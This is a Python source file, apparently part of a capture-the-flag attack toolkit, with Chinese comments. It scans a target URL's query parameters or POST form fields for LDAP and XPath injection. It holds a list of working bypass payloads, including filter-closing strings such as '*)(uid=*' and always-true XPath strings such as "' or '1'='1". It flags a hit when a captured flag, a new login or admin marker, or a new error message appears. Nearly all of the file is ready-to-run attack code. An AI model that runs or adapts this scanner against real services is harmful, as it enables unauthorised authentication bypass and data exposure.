#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""hdr_scan.py —— HDR 注入扫描（LDAP / XPath 注入绕过）。

向查询参数（或 POST 表单字段）投递 LDAP 通配/过滤闭合载荷与 XPath 永真载荷，
命中判据：响应出现 flag，或从基线“未登录/错误”变为登录成功/管理员/认证通过，或报错特征新增。
"""
import os
import sys
import urllib.parse

sys.path.insert(0, os.path.dirname(os.path.dirname(os.path.abspath(__file__))))
from wc import *  # noqa: F401,F403

SUCCESS_RX = re.compile(
    r'(登录成功|欢迎管理员|login\s+success|\bwelcome\b|authenticated|'
    r'"login"\s*:\s*true|"role"\s*:\s*"admin"|uid\s*=\s*0)',
    re.I,
)
ERROR_RX = re.compile(
    r'(ldap|filter|syntax\s+error|invalid\s+(?:dn|filter)|xpath|XPathException|'
    r'编译错误|无效的过滤|查询异常)',
    re.I,
)
LDAP_PAYLOADS = [
    ("LDAP 通配 *", "*"),
    ("LDAP 过滤闭合 *)(uid=*)", "*)(uid=*"),
    ("LDAP 恒真 admin)(&(1=1))", "admin)(&(1=1)"),
    ("LDAP 或条件 *)(|(cn=*))", "*)(|(cn=*))"),
    ("LDAP 前缀 admin*", "admin*"),
]
XPATH_PAYLOADS = [
    ("XPath 永真 ' or '1'='1", "' or '1'='1"),
    ("XPath 永真 admin' or '1'='1", "admin' or '1'='1"),
    ("XPath 永真 1' or '1'='1' or '1'='1", "1' or '1'='1' or '1'='1"),
    ("XPath 轴逃逸 x'] | //* | a['", "x'] | //* | a['"),
    ("XPath 注释截断 ' or 1=1--", "' or 1=1--"),
]


def _candidates(url, kind, custom=""):
    if custom.strip():
        k = "xpath" if "xpath" in kind.lower() else ("ldap" if "ldap" in kind.lower() else "hdr")
        return [("%s 自定义 payload" % k.upper(), k, custom.strip())]
    order_xpath = ("xpath" in url.lower())
    xp = [("xpath", n, p) for n, p in XPATH_PAYLOADS]
    ld = [("ldap", n, p) for n, p in LDAP_PAYLOADS]
    if kind == "ldap":
        return ld
    if kind == "xpath":
        return xp
    return (xp + ld) if order_xpath else (ld + xp)


def main():
    ap = common_parser("HDR 注入扫描：LDAP 通配/闭合绕过 + XPath 永真载荷")
    ap.add_argument("--method", default="GET", choices=["GET", "POST"], help="默认 GET")
    ap.add_argument("--data", default="", help="POST 表单数据")
    ap.add_argument("--kind", default="auto", help="auto / ldap / xpath（也接受自定义字符串）")
    ap.add_argument("--payload", default="", help="自定义 payload（非空只测它）")
    ap.add_argument("--all-params", action="store_true", help="测试 URL 中全部参数")
    a = ap.parse_args()
    hd = headers_from(a)
    rows = []

    pairs = urllib.parse.parse_qsl(urllib.parse.urlsplit(a.url).query, keep_blank_values=True)
    if a.all_params and len(pairs) > 1:
        params = [k for k, _ in pairs]
    else:
        params = [pick_param(a.url, a.param) or (pairs[0][0] if pairs else "user")]
    cands = _candidates(a.url, a.kind, a.payload)

    for param in params:
        base_url = build_url(a.url, param, base_value(a.url, param) or "guest")
        st0, base_text, base_hdrs, _dt = request(base_url, "GET", None, hd, a.timeout)
        base_ok = bool(SUCCESS_RX.search(base_text or ""))
        base_err = bool(ERROR_RX.search(base_text or ""))
        base_flags = set(find_flags(base_text) + find_flags_in_headers(base_hdrs))
        for kind, name, pl in cands:
            req_url = build_url(a.url, param, pl)
            st, text, hdrs, _ = request(req_url, "GET", None, hd, a.timeout)
            if st == 0:
                continue
            flags = [f for f in (find_flags(text) + find_flags_in_headers(hdrs)) if f not in base_flags]
            succ = bool(SUCCESS_RX.search(text or "")) and not base_ok
            err = bool(ERROR_RX.search(text or "")) and not base_err
            if flags or succ:
                ev = flags[0] if flags else (text or "").replace("\n", " ")[:120]
                row = {"level": "high", "cat": "hdr", "hdr_kind": kind,
                       "name": "%s 注入绕过（%s）" % (kind.upper(), name),
                       "param": param, "payload": pl, "evidence": ev}
                if flags:
                    row["flag"] = flags[0]
                rows.append(row)
                break
            if err:
                rows.append({"level": "medium", "cat": "hdr", "hdr_kind": kind,
                             "name": "%s 注入报错特征（%s）" % (kind.upper(), name),
                             "param": param, "payload": pl,
                             "evidence": (text or "").replace("\n", " ")[:120]})
                break
        if a.method == "POST" and a.data:
            form0 = urllib.parse.parse_qsl(a.data, keep_blank_values=True)
            hform = dict(hd)
            hform.setdefault("Content-Type", "application/x-www-form-urlencoded")
            for kind, name, pl in cands:
                out = [(k, pl if k == param else v) for k, v in form0] or [(param, pl)]
                st, text, hdrs, _ = request(a.url, "POST", urllib.parse.urlencode(out), hform, a.timeout)
                if st == 0:
                    continue
                flags = [f for f in (find_flags(text) + find_flags_in_headers(hdrs)) if f not in base_flags]
                succ = bool(SUCCESS_RX.search(text or "")) and not base_ok
                if flags or succ:
                    row = {"level": "high", "cat": "hdr", "hdr_kind": kind,
                           "name": "%s 注入绕过（POST %s）" % (kind.upper(), name),
                           "param": param, "payload": pl,
                           "evidence": flags[0] if flags else (text or "").replace("\n", " ")[:120]}
                    if flags:
                        row["flag"] = flags[0]
                    rows.append(row)
                    break

    write_scan(a, rows)
    return 0


if __name__ == "__main__":
    sys.exit(main())
